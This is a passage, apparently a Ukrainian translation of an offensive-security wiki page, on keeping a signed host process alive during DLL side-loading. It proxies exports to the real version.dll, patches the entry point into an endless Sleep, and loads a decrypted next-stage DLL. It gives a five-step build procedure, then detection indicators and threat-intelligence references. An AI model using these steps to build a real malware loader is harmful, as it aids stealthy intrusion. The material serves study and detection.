У деяких ланцюжках підвантаження DLL застосовують **заходи для забезпечення стабільності**, щоб легітимний хост залишався активним достатньо довго для належного завантаження наступних етапів, а не завершувався аварійно після завантаження шкідливої DLL.<sup>[[11]](#references)</sup>

Спостережувана схема
- Розмістити довірений EXE поруч зі шкідливою DLL, використавши очікуване ім’я залежності, наприклад `version.dll`.
- Шкідлива DLL **проксує кожну очікувану експортовану функцію** до справжньої системної DLL (наприклад, `%SystemRoot%\\System32\\version.dll`), тож імпорти й далі успішно розв’язуються, а процес хоста продовжує працювати.
- Після завантаження шкідлива DLL **патчить точку входу хоста**, щоб основний потік потрапив у нескінченний цикл `Sleep`, а не завершився чи виконав ділянки коду, які призвели б до завершення процесу.
- Новий потік виконує справжню шкідливу роботу: розшифровує ім’я або шлях до DLL наступного етапу (часто використовують RC4/XOR), а потім запускає її за допомогою `LoadLibrary`.

Чому це важливо
- Звичайне проксування DLL зберігає сумісність API, але не гарантує, що хост залишатиметься активним достатньо довго для наступних етапів.
- Утримання основного потоку в `Sleep(INFINITE)` — простий спосіб залишити підписаний процес у пам’яті, поки завантажувач виконує розшифрування, підготовку наступного етапу або початкове мережеве завантаження в робочому потоці.
- Пошук лише підозрілого `DllMain` не виявить цю схему, якщо важлива активність починається після патчення точки входу хоста й запуску додаткового потоку.

Мінімальний порядок дій
1. Скопіювати EXE підписаного хоста й визначити DLL, яку він знаходить у локальному каталозі.
2. Створити проксі-DLL, що експортує ті самі функції та переспрямовує їх до легітимної DLL.
3. У `DllMain(DLL_PROCESS_ATTACH)` створити робочий потік.
4. Із цього потоку пропатчити точку входу хоста або стартову процедуру основного потоку так, щоб потік зациклився на `Sleep`.
5. Розшифрувати ім’я DLL наступного етапу або конфігурацію та викликати `LoadLibrary` чи вручну відобразити пейлоад у пам’яті.

Орієнтири для захисту
- Підписані процеси, що завантажують `version.dll` або подібні поширені бібліотеки з власного каталогу застосунку, а не із `System32`.
- Патчі в пам’яті за адресою точки входу процесу невдовзі після завантаження образу, особливо переходи чи виклики, перенаправлені до `Sleep`/`SleepEx`.
- Потоки, створені проксі-DLL, які відразу викликають `LoadLibrary` для другої DLL із розшифрованим іменем.
- Проксі-DLL з усіма експортованими функціями, розміщені поруч із виконуваними файлами постачальників у доступних для запису каталогах підготовки, як-от `ProgramData`, `%TEMP%` або шляхи розпакованих архівів.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Red Canary – Аналітичні відомості розвідки загроз: січень 2026 року](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 — Підвищення привілеїв за допомогою TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store — TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: перехоплення DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Перехоплення DLL у Windows. Простий приклад на C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore розгортає нове шкідливе ПЗ, спрямоване на Європу](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: коли перехоплення DLL поєднується з допоміжними засобами Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Цифрові двійники: анатомія еволюції кампаній із видаванням себе за інших, що поширюють Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Зближення інтересів: аналіз груп загроз, націлених на уряд країни Південно-Східної Азії](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Усередині Ink Dragon: розкриття ретрансляційної мережі та внутрішніх механізмів прихованої наступальної операції](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Бекдор Chrysalis: детальний аналіз інструментарію Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: ланцюжок ZipSlip → перехоплення DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Відстеження шпигунських кампаній іранської APT-групи Screening Serpens у 2026 році](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Елемент `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Елемент `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Елемент `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Елемент `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Елемент `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Елемент `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Форсаж: операції Nimbus Manticore під час іранського конфлікту](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Дії завдань](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 атакує уряди країн Південно-Східної Азії та критичну інфраструктуру](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Відтворення та виявлення перехоплення порядку пошуку DLL у Windows за допомогою Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Створення нативних бібліотек за допомогою Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Нативні експортовані функції за допомогою Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Порядок пошуку бібліотек динамічного компонування](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Формат PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Виявлення варіанта SectopRAT, вбудованого в легітимне програмне забезпечення](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Викрадення LIGHTSHOW (частина перша)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Операція FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Фреймворк NetamLoader для завантаження .NET на основі XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks перехоплює механізм просування бренду Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
